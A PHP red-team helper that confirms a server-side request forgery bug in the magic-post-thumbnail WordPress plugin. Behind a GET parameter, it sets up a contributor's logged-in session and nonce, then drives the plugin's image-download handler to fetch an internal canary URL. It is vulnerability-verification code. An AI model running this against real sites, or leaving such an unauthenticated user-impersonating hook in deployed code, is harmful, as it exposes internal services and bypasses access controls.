<?php
/**
 * RT helper: magic-post-thumbnail SSRF dynamic confirmation.
 * Directly invokes the vulnerable handler in-process with a valid contributor
 * nonce context. Avoids wp_remote_post self-referencing issues.
 *
 * Access: GET http://localhost:8080/?rt_mpt_ssrf=1
 * Remove after verification.
 */
if (!isset($_GET['rt_mpt_ssrf'])) return;

add_action('init', function() {
    $u = get_user_by('login', 'ssrftester');
    if (!$u) { wp_die('RT: user not found'); }

    // Build contributor auth context in this HTTP process
    $expiration = time() + 3600;
    $manager    = WP_Session_Tokens::get_instance($u->ID);
    $token      = $manager->create($expiration);
    $cookie_val = wp_generate_auth_cookie($u->ID, $expiration, 'logged_in', $token);

    $_COOKIE[LOGGED_IN_COOKIE] = $cookie_val;
    wp_set_current_user($u->ID);

    // Generate a valid nonce for this user+session
    $nonce = wp_create_nonce('mpt_gutenberg_block');

    // Verify our nonce works before calling the handler
    $verify = wp_verify_nonce($nonce, 'mpt_gutenberg_block');

    $canary   = 'RTSSRF_' . bin2hex(random_bytes(4));
    $ssrf_url = 'http://internal-secret/' . $canary;

    header('Content-Type: text/plain; charset=utf-8');
    echo "=== RT MPT SSRF VERIFY ===\n";
    echo "USER: {$u->ID} (" . implode(',', $u->roles) . ")\n";
    echo "NONCE: {$nonce}\n";
    echo "NONCE_VERIFY: {$verify}\n";  // should be 1 or 2
    echo "CANARY: {$canary}\n";
    echo "SSRF_URL: {$ssrf_url}\n";

    if (!$verify) {
        echo "FAIL: nonce does not verify in this context\n";
        echo "=== END ===\n";
        exit;
    }

    // Set up $_POST and $_REQUEST to mimic the AJAX call
    $_POST['action']    = 'block_downloading_image';
    $_POST['nonce']     = $nonce;
    $_POST['url_image'] = $ssrf_url;
    $_REQUEST['nonce']  = $nonce;
    $_REQUEST['action'] = 'block_downloading_image';

    // Intercept download_url outbound to log what it tried to fetch
    // (pre_http_request fires for wp_remote_* which download_url uses)
    add_filter('pre_http_request', function($pre, $args, $url) use ($canary) {
        if (strpos($url, $canary) !== false) {
            // Log the SSRF attempt and let it proceed (or block and record)
            file_put_contents(
                '/tmp/rt_ssrf_log.txt',
                date('c') . " SSRF_HIT url={$url}\n",
                FILE_APPEND
            );
            // Let it proceed to actually hit internal-secret
            return false;
        }
        return $pre;
    }, 10, 3);

    echo "INVOKING HANDLER...\n";
    ob_start();

    // Suppress wp_die from check_ajax_referer / handler exit
    add_filter('wp_die_ajax_handler', function() {
        return function($msg, $title, $args) {
            throw new Exception("wp_die: {$msg}");
        };
    });

    try {
        // Directly invoke the handler via do_action
        // The plugin class instance registered the callback on init
        do_action('wp_ajax_block_downloading_image');
        $handler_output = ob_get_clean();
        echo "HANDLER_OUTPUT: {$handler_output}\n";
    } catch (Exception $e) {
        $handler_output = ob_get_clean();
        echo "HANDLER_OUTPUT: {$handler_output}\n";
        echo "EXCEPTION: " . $e->getMessage() . "\n";
    }

    // Check if the SSRF log was written
    if (file_exists('/tmp/rt_ssrf_log.txt')) {
        echo "SSRF_LOG:\n" . file_get_contents('/tmp/rt_ssrf_log.txt') . "\n";
        unlink('/tmp/rt_ssrf_log.txt');
    } else {
        echo "SSRF_LOG: (no log file - handler may not have reached download_url)\n";
    }

    echo "=== END ===\n";
    exit;
}, 1);
